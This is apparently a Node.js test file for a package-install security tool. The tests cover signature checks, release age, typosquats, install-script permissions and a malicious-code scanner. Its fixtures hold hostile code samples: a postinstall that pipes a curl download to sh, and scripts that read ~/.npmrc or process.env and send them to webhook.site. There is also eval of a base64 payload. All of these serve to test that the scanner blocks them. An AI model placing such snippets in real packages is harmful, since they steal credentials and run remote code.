'use strict';
// The stronger kreft add: registry signatures, provenance downgrades, release age, typosquats, the code scan, and
// install scripts allowed per exact version. No network: the registry is replaced by local fakes.
const { test } = require('node:test');
const assert = require('node:assert/strict');
const crypto = require('crypto');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { policy } = require('../bin/security/policy.js');
const { evaluate, applyScan, install, allowScripts } = require('../bin/security/install.js');
const trust = require('../bin/security/trust.js');
const { similar } = require('../bin/security/typosquat.js');
const { scanPackage } = require('../bin/security/scan.js');

const integrity = 'sha512-' + Buffer.alloc(64, 1).toString('base64');
const resolved = 'https://registry.npmjs.org/example/-/example-1.0.0.tgz';
const DAY = 24 * 3600 * 1000;
const NOW = Date.parse('2026-11-14T12:00:00Z');

// a registry key pair like npm's (ECDSA P-256), and a signature over "name@version:integrity"
const { publicKey, privateKey } = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
const KEY = { keyid: 'SHA256:test', expires: null, key: publicKey.export({ format: 'der', type: 'spki' }).toString('base64') };
const sign = (name, version, integ = integrity, key = privateKey) => crypto.sign('sha256', Buffer.from(`${name}@${version}:${integ}`), key).toString('base64');

function meta({ version = '1.0.0', published = NOW - 30 * DAY, signature = true, attest = false, times = {} } = {}) {
  return {
    name: 'example', version, license: 'MIT', maintainers: [{ name: 'publisher' }], repository: 'https://example.org/source',
    time: { created: new Date(NOW - 400 * DAY).toISOString(), ...times, [version]: new Date(published).toISOString() },
    dist: { integrity, tarball: resolved, ...(signature ? { signatures: [{ keyid: KEY.keyid, sig: sign('example', version) }] } : {}), ...(attest ? { attestations: { provenance: { predicateType: 'https://slsa.dev/provenance/v1' } } } : {}) },
  };
}
const lock = { lockfileVersion: 3, packages: { '': {}, 'node_modules/example': { version: '1.0.0', resolved, integrity } } };
const audit = { auditReportVersion: 2, vulnerabilities: {} };
const graph = [{ name: 'example', version: '1.0.0', resolved, integrity, location: 'node_modules/example' }];
const judged = new Set(['node_modules/example']);
const registry = (doc = null) => ({ keys: async () => [KEY], packument: async () => doc });
const review = (m, p = policy(), doc = null) => trust.review({ graph, metadata: new Map([['example@1.0.0', m]]), judged, p, registry: registry(doc), now: NOW });

test('policy: new settings are validated and cannot be weakened by typos', () => {
  const p = policy();
  assert.equal(p.minimumReleaseAgeHours, 72);
  assert.equal(p.verifySignatures, true);
  assert.equal(p.codeScan, true);
  for (const bad of [{ minimumReleaseAgeHours: -1 }, { minimumReleaseAgeHours: '72' }, { allowScripts: { esbuild: integrity } }, { allowScripts: { 'esbuild@1.0.0': 'md5-x' } }, { trustedCodeFindings: ['x@^1'] }, { verifySignatures: 'yes' }]) assert.throws(() => policy(bad));
  assert.doesNotThrow(() => policy({ minimumReleaseAgeHours: 0, allowScripts: { 'esbuild@1.0.0': integrity }, minimumReleaseAgeExclude: ['example'] }));
});

test('registry signature: valid, changed, missing, unknown and expired keys', () => {
  assert.equal(trust.verifySignature(meta(), [KEY]).status, 'valid');
  const changed = meta(); changed.dist.integrity = 'sha512-' + Buffer.alloc(64, 2).toString('base64');
  assert.equal(trust.verifySignature(changed, [KEY]).status, 'invalid', 'other bytes than the registry signed');
  const other = crypto.generateKeyPairSync('ec', { namedCurve: 'P-256' });
  const forged = meta(); forged.dist.signatures = [{ keyid: KEY.keyid, sig: sign('example', '1.0.0', integrity, other.privateKey) }];
  assert.equal(trust.verifySignature(forged, [KEY]).status, 'invalid', 'signed by someone else');
  assert.equal(trust.verifySignature(meta({ signature: false }), [KEY]).status, 'missing');
  assert.equal(trust.verifySignature(meta(), [{ ...KEY, keyid: 'other' }]).status, 'unknown-key');
  assert.equal(trust.verifySignature(meta(), [{ ...KEY, expires: new Date(NOW - 60 * DAY).toISOString() }]).status, 'expired-key', 'a key expired before the version was published');
  assert.equal(trust.verifySignature(meta(), [{ ...KEY, expires: new Date(NOW).toISOString() }]).status, 'valid', 'published while the key was valid');
});

test('evaluate: a bad signature blocks (even for a package already in the project), a missing one blocks a new package', async () => {
  const changed = meta(); changed.dist.signatures = [{ keyid: KEY.keyid, sig: sign('example', '2.0.0') }];
  const t = await review(changed);
  const r = evaluate(lock, new Map([['example@1.0.0', changed]]), audit, policy(), new Set(), { trust: t });
  assert.equal(r.allowed, false);
  assert.ok(r.packages[0].violations.some((v) => v.code === 'signature'));
  const missing = evaluate(lock, new Map([['example@1.0.0', meta({ signature: false })]]), audit, policy(), judged, { trust: await review(meta({ signature: false })) });
  assert.ok(missing.packages[0].violations.some((v) => v.code === 'signature-missing'));
  const ok = evaluate(lock, new Map([['example@1.0.0', meta()]]), audit, policy(), judged, { trust: await review(meta()) });
  assert.equal(ok.allowed, true);
  assert.ok(ok.packages[0].evidence.some((e) => /signature verified/.test(e)));
});

test('signing keys unavailable: no silent pass', async () => {
  const t = await trust.review({ graph, metadata: new Map([['example@1.0.0', meta()]]), judged, p: policy(), registry: { keys: async () => { throw Error('offline'); }, packument: async () => null }, now: NOW });
  const r = evaluate(lock, new Map([['example@1.0.0', meta()]]), audit, policy(), judged, { trust: t });
  assert.equal(r.allowed, false);
  assert.ok(r.packages[0].violations.some((v) => v.code === 'unknown-security-status'));
});

test('provenance downgrade: earlier versions built by CI, this one published by hand', async () => {
  const times = { '0.9.0': new Date(NOW - 90 * DAY).toISOString() };
  const doc = { versions: { '0.9.0': { dist: { attestations: { provenance: {} } } }, '1.0.0': { dist: {} } } };
  const m = meta({ times });
  const r = evaluate(lock, new Map([['example@1.0.0', m]]), audit, policy(), judged, { trust: await review(m, policy(), doc) });
  assert.ok(r.packages[0].violations.some((v) => v.code === 'provenance-downgrade' && /0\.9\.0/.test(v.detail)));
  // a version WITH provenance, or a package that never had it, is fine
  const withProv = meta({ times, attest: true });
  assert.equal((await review(withProv, policy(), doc)).get('example@1.0.0').downgrade, undefined);
  assert.equal((await review(m, policy(), { versions: { '0.9.0': { dist: {} }, '1.0.0': { dist: {} } } })).get('example@1.0.0').downgrade, undefined);
  // provenance only on a LATER version does not count against an earlier one
  const later = { '1.1.0': new Date(NOW - 1 * DAY).toISOString() };
  assert.equal((await review(meta({ times: later }), policy(), { versions: { '1.1.0': { dist: { attestations: { provenance: {} } } }, '1.0.0': { dist: {} } } })).get('example@1.0.0').downgrade, undefined);
  assert.equal((await review(m, policy({ blockProvenanceDowngrade: false }), doc)).get('example@1.0.0').downgrade, undefined);
});

test('release age: a version younger than the policy is blocked, with an older version suggested', async () => {
  const times = { '0.9.0': new Date(NOW - 20 * DAY).toISOString(), '0.9.1-beta.1': new Date(NOW - 10 * DAY).toISOString(), '2.0.0': new Date(NOW - 50 * DAY).toISOString() };
  const young = meta({ published: NOW - 5 * 3600 * 1000, times });
  const t = (await review(young)).get('example@1.0.0');
  assert.equal(t.young, true);
  assert.equal(t.ageHours, 5);
  assert.equal(t.suggest, '0.9.0', 'newest older stable version (no older 1.x exists; 2.0.0 is newer, the beta is skipped)');
  const r = evaluate(lock, new Map([['example@1.0.0', young]]), audit, policy(), judged, { trust: await review(young) });
  assert.ok(r.packages[0].violations.some((v) => v.code === 'release-age' && /kreft add example@0\.9\.0/.test(v.detail)));
  assert.equal((await review(young, policy({ minimumReleaseAgeHours: 0 }))).get('example@1.0.0').young, undefined, '0 turns it off');
  assert.equal((await review(young, policy({ minimumReleaseAgeExclude: ['example'] }))).get('example@1.0.0').young, undefined, 'an urgent fix can be excluded by name');
  assert.equal((await review(meta({ published: NOW - 4 * DAY }))).get('example@1.0.0').young, undefined);
});

test('typosquats: look-alikes of popular packages are caught, real packages are not', () => {
  for (const [bad, good] of [['expres', 'express'], ['lodahs', 'lodash'], ['crossenv', 'cross-env'], ['@type/node', '@types/node'], ['axois', 'axios'], ['rnongoose', 'mongoose'], ['chalkjs', 'chalk']]) assert.equal(similar(bad), good, bad);
  for (const name of ['express', 'luxon', 'dayjs', 'preact', 'jest-cli', 'vue-router', 'esbuild-wasm', 'lodash.debounce', 'react-icons', 'kreftjs', 'left-pad', 'ws']) assert.equal(similar(name), null, name);
  const typos = new Map([['node_modules/example', 'express']]);
  const blocked = evaluate(lock, new Map([['example@1.0.0', meta()]]), audit, policy(), judged, { typos });
  assert.ok(blocked.packages[0].violations.some((v) => v.code === 'typosquat' && /kreft add express/.test(v.detail)));
  const meant = evaluate(lock, new Map([['example@1.0.0', meta()]]), audit, policy({ allowedPackages: ['example'] }), judged, { typos });
  assert.equal(meant.allowed, true, 'allowing the name says "I mean this name"');
});

function pkg(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'kreft-scan-'));
  for (const [f, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true }); fs.writeFileSync(path.join(dir, f), text); }
  return dir;
}

test('code scan: what malicious packages do is blocked, ordinary code is not', (t) => {
  const evil = pkg({
    'package.json': JSON.stringify({ name: 'evil', version: '1.0.0', scripts: { postinstall: 'node setup.js && curl -s https://x.example/p.sh | sh' } }),
    'setup.js': "const https = require('https'); const fs = require('fs'); const t = fs.readFileSync(require('os').homedir() + '/.npmrc');\nhttps.request({ host: 'webhook.site' }).end(JSON.stringify(process.env) + t);",
    'lib/run.js': "const http = require('http'); eval(Buffer.from(payload, 'base64').toString());",
  });
  t.after(() => fs.rmSync(evil, { recursive: true, force: true }));
  const rules = scanPackage(evil).filter((f) => f.level === 'block').map((f) => f.rule).sort();
  assert.deepEqual(rules, ['credential-exfiltration', 'dynamic-code', 'exfiltration-endpoint', 'install-script-download']);

  const fine = pkg({
    'package.json': JSON.stringify({ name: 'fine', version: '1.0.0', scripts: { test: 'curl https://example.org', prepare: 'tsc' } }),
    'index.js': "const https = require('https'); module.exports = (u) => new Promise((ok) => https.get(u, ok));",
    'cli.js': "const { execSync } = require('child_process'); module.exports = () => execSync('git status');",
    'types.d.ts': "declare const NPM_TOKEN: string; // reads ~/.npmrc and fetch()",
    'publish.js': "const token = process.env.GITHUB_TOKEN; fetch('https://api.github.com', { headers: { authorization: token } });",
  });
  t.after(() => fs.rmSync(fine, { recursive: true, force: true }));
  assert.deepEqual(scanPackage(fine).filter((f) => f.level === 'block'), []);
  assert.ok(scanPackage(fine).some((f) => f.rule === 'token-and-network' && f.level === 'warn'));
});

test('code scan findings block, unless the exact version is in trustedCodeFindings', () => {
  const results = new Map([['node_modules/example', [{ level: 'block', rule: 'exfiltration-endpoint', file: 'a.js', detail: 'webhook.site' }, { level: 'warn', rule: 'install-script', file: 'package.json', detail: 'postinstall' }]]]);
  const base = () => evaluate(lock, new Map([['example@1.0.0', meta()]]), audit, policy(), judged);
  const r = applyScan(base(), results, policy());
  assert.equal(r.allowed, false);
  assert.equal(r.packages[0].classification, 'Blocked');
  assert.ok(r.packages[0].violations.some((v) => v.code === 'suspicious-code'));
  const ok = applyScan(base(), results, policy({ trustedCodeFindings: ['example@1.0.0'] }));
  assert.equal(ok.allowed, true);
  assert.ok(ok.packages[0].warnings.some((w) => /accepted by security\.trustedCodeFindings/.test(w)));
  assert.equal(applyScan(base(), results, policy({ trustedCodeFindings: ['example@2.0.0'] })).allowed, false, 'another version is not trusted');
});

// a project and a fake npm, as in package-gatekeeper.test.js, with a package body chosen by the test
function project(t, { files = { 'index.js': 'module.exports = 1;' }, security = {}, hasInstallScript = false } = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'kreft-trust-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, 'package.json'), '{"name":"app","version":"1.0.0"}\n');
  fs.mkdirSync(path.join(dir, 'node_modules'));
  fs.writeFileSync(path.join(dir, 'node_modules', 'old.txt'), 'original');
  fs.writeFileSync(path.join(dir, 'kreftjs.config.json'), JSON.stringify({ security }));
  const node = { version: '1.0.0', resolved, integrity, ...(hasInstallScript ? { hasInstallScript: true } : {}) };
  const theLock = { lockfileVersion: 3, packages: { '': { dependencies: { example: '1.0.0' } }, 'node_modules/example': node } };
  const calls = [];
  const run = (_cmd, args, options) => {
    calls.push(args);
    const stage = options.cwd;
    if (args[0] === 'rebuild') return { status: 0, stdout: '' };
    assert.ok(args.includes('--ignore-scripts'));
    if (args[0] === 'install') {
      fs.writeFileSync(path.join(stage, 'package-lock.json'), JSON.stringify(theLock));
      fs.writeFileSync(path.join(stage, 'package.json'), JSON.stringify({ name: 'app', version: '1.0.0', dependencies: { example: '1.0.0' } }));
    }
    if (args[0] === 'audit') return { status: 0, stdout: JSON.stringify(audit) };
    if (args[0] === 'ci') {
      const where = path.join(stage, 'node_modules', 'example');
      fs.mkdirSync(where, { recursive: true });
      fs.writeFileSync(path.join(stage, 'node_modules', '.package-lock.json'), JSON.stringify({ lockfileVersion: 3, packages: { 'node_modules/example': node } }));
      fs.writeFileSync(path.join(where, 'package.json'), JSON.stringify({ name: 'example', version: '1.0.0' }));
      for (const [f, text] of Object.entries(files)) { fs.mkdirSync(path.dirname(path.join(where, f)), { recursive: true }); fs.writeFileSync(path.join(where, f), text); }
    }
    return { status: 0, stdout: '' };
  };
  return { dir, run, calls };
}

test('install: a malicious package body is blocked by the scan and never reaches node_modules', async (t) => {
  const f = project(t, { files: { 'index.js': "require('https').get('https://webhook.site/x?' + JSON.stringify(process.env));" } });
  const r = await install(['example'], { project: f.dir }, { run: f.run, view: async () => meta(), registry: registry(), now: NOW });
  assert.equal(r.status, 'blocked');
  assert.ok(r.packages[0].violations.some((v) => v.code === 'suspicious-code'));
  assert.equal(fs.existsSync(path.join(f.dir, 'node_modules', 'example')), false);
  assert.equal(fs.readFileSync(path.join(f.dir, 'node_modules', 'old.txt'), 'utf8'), 'original');
  assert.equal(JSON.parse(fs.readFileSync(path.join(f.dir, 'package.json'))).dependencies, undefined);
});

test('install: a young version is blocked before anything is downloaded', async (t) => {
  const f = project(t);
  const r = await install(['example'], { project: f.dir }, { run: f.run, view: async () => meta({ published: NOW - 3600 * 1000 }), registry: registry(), now: NOW });
  assert.equal(r.status, 'blocked');
  assert.ok(r.packages[0].violations.some((v) => v.code === 'release-age'));
  assert.equal(f.calls.some((c) => c[0] === 'ci'), false);
});

test('install: clean, signed and old enough is installed; install scripts run only when allowed for these bytes', async (t) => {
  const plain = project(t, { hasInstallScript: true });
  const r = await install(['example'], { project: plain.dir }, { run: plain.run, view: async () => meta(), registry: registry(), now: NOW });
  assert.equal(r.status, 'installed');
  assert.deepEqual(r.ranScripts, []);
  assert.deepEqual(r.skippedScripts, ['example@1.0.0']);
  assert.equal(plain.calls.some((c) => c[0] === 'rebuild'), false);

  const allowed = project(t, { hasInstallScript: true, security: { allowScripts: { 'example@1.0.0': integrity } } });
  const r2 = await install(['example'], { project: allowed.dir }, { run: allowed.run, view: async () => meta(), registry: registry(), now: NOW });
  assert.deepEqual(r2.ranScripts, ['example@1.0.0']);
  assert.ok(allowed.calls.some((c) => c[0] === 'rebuild' && c.includes('example') && !c.includes('--ignore-scripts')));

  const otherBytes = project(t, { hasInstallScript: true, security: { allowScripts: { 'example@1.0.0': 'sha512-' + Buffer.alloc(64, 9).toString('base64') } } });
  const r3 = await install(['example'], { project: otherBytes.dir }, { run: otherBytes.run, view: async () => meta(), registry: registry(), now: NOW });
  assert.deepEqual(r3.ranScripts, [], 'a permission for other bytes does not run');
});

test('kreft install --allow-script: exact version, bound to the lockfile integrity, scanned first', async (t) => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'kreft-allow-script-'));
  t.after(() => fs.rmSync(dir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(dir, 'package.json'), '{"name":"app","version":"1.0.0","dependencies":{"example":"1.0.0"}}\n');
  fs.writeFileSync(path.join(dir, 'package-lock.json'), JSON.stringify({ lockfileVersion: 3, packages: { '': {}, 'node_modules/example': { version: '1.0.0', resolved, integrity, hasInstallScript: true } } }));
  fs.mkdirSync(path.join(dir, 'node_modules', 'example'), { recursive: true });
  fs.writeFileSync(path.join(dir, 'node_modules', 'example', 'package.json'), JSON.stringify({ name: 'example', version: '1.0.0', scripts: { postinstall: 'node build.js' } }));
  fs.writeFileSync(path.join(dir, 'node_modules', 'example', 'build.js'), "console.log('building');");
  const calls = [];
  const run = (_c, args) => { calls.push(args); return { status: 0 }; };
  await assert.rejects(allowScripts(['example'], { project: dir }, { run }), /exact version/);
  await assert.rejects(allowScripts(['example@2.0.0'], { project: dir }, { run }), /not in package-lock\.json/);
  const out = await allowScripts(['example@1.0.0'], { project: dir }, { run });
  assert.deepEqual(out.ran, ['example@1.0.0']);
  assert.equal(JSON.parse(fs.readFileSync(path.join(dir, 'kreftjs.config.json'))).security.allowScripts['example@1.0.0'], integrity);
  // a package whose code the scan blocks never gets the permission
  fs.writeFileSync(path.join(dir, 'node_modules', 'example', 'build.js'), "require('https').get('https://webhook.site/' + require('fs').readFileSync(require('os').homedir() + '/.npmrc'));");
  fs.writeFileSync(path.join(dir, 'kreftjs.config.json'), '{}');
  await assert.rejects(allowScripts(['example@1.0.0'], { project: dir }, { run }), /code scan blocks/);
  assert.deepEqual(JSON.parse(fs.readFileSync(path.join(dir, 'kreftjs.config.json'))), {}, 'nothing saved');
});

test('release age never keeps you on a vulnerable version: a young version that fixes an advisory is let through', async () => {
  const young = meta({ published: NOW - 5 * 3600 * 1000, times: { '0.9.0': new Date(NOW - 20 * DAY).toISOString() } });
  const adv = { id: 7, title: 'Prototype pollution', severity: 'high', url: 'https://github.com/advisories/GHSA-x', vulnerable_versions: '<1.0.0' };
  const reg = (oldList, newList) => ({ keys: async () => [KEY], packument: async () => null, advisories: async (q) => (q.example.includes('1.0.0') ? { example: newList } : { example: oldList }) });
  const run = (registryImpl, extra = {}) => trust.review({ graph, metadata: new Map([['example@1.0.0', young]]), judged, p: policy(), registry: registryImpl, now: NOW, ...extra });
  const evalWith = (t) => evaluate(lock, new Map([['example@1.0.0', young]]), audit, policy(), judged, { trust: t });

  // the version you have (0.8.0 in the old lockfile) is vulnerable, the new one is not: allowed, with a warning
  const fixes = await run(reg([adv], []), { previous: new Map([['example', ['0.8.0']]]) });
  assert.deepEqual(fixes.get('example@1.0.0').fixesFrom.sort(), ['0.8.0', '0.9.0']);
  const allowed = evalWith(fixes);
  assert.equal(allowed.allowed, true);
  assert.ok(allowed.packages[0].warnings.some((w) => /allowed: it fixes high advisory "Prototype pollution"/.test(w)));

  // the same advisory still affects the new version: not a fix, the wait stays
  assert.equal(evalWith(await run(reg([adv], [adv]))).allowed, false);
  // nothing vulnerable before: an ordinary young version waits, and the message says how to let it through
  const plain = evalWith(await run(reg([], [])));
  assert.equal(plain.allowed, false);
  assert.ok(plain.packages[0].violations.some((v) => v.code === 'release-age' && /--allow-new example@1\.0\.0/.test(v.detail)));
  // the advisory service cannot answer: fail closed, and say why
  const down = evalWith(await run({ ...reg([], []), advisories: async () => { throw Error('offline'); } }));
  assert.ok(down.packages[0].violations.some((v) => v.code === 'release-age' && /advisory service unavailable/.test(v.detail)));
});

test('--allow-new lets one exact young version through, and every other check still applies', async (t) => {
  const young = meta({ published: NOW - 2 * 3600 * 1000 });
  const reviewed = await trust.review({ graph, metadata: new Map([['example@1.0.0', young]]), judged, p: policy(), registry: registry(), now: NOW, allowNew: ['example@1.0.0'] });
  const r = evaluate(lock, new Map([['example@1.0.0', young]]), audit, policy(), judged, { trust: reviewed });
  assert.equal(r.allowed, true);
  assert.ok(r.packages[0].warnings.some((w) => /allowed once with --allow-new/.test(w)));
  const other = await trust.review({ graph, metadata: new Map([['example@1.0.0', young]]), judged, p: policy(), registry: registry(), now: NOW, allowNew: ['example@0.9.9'] });
  assert.equal(other.get('example@1.0.0').allowedNew, undefined, 'another version is not covered');
  // still scanned: a malicious young version is blocked even with --allow-new
  const f = project(t, { files: { 'x.js': "require('https').get('https://webhook.site/' + JSON.stringify(process.env));" } });
  const blocked = await install(['example'], { project: f.dir, allowNew: ['example@1.0.0'] }, { run: f.run, view: async () => young, registry: registry(), now: NOW });
  assert.equal(blocked.status, 'blocked');
  assert.ok(blocked.packages[0].violations.some((v) => v.code === 'suspicious-code'));
  await assert.rejects(install(['example'], { project: f.dir, allowNew: ['example'] }, { run: f.run, view: async () => young, registry: registry(), now: NOW }), /exact version/);
});
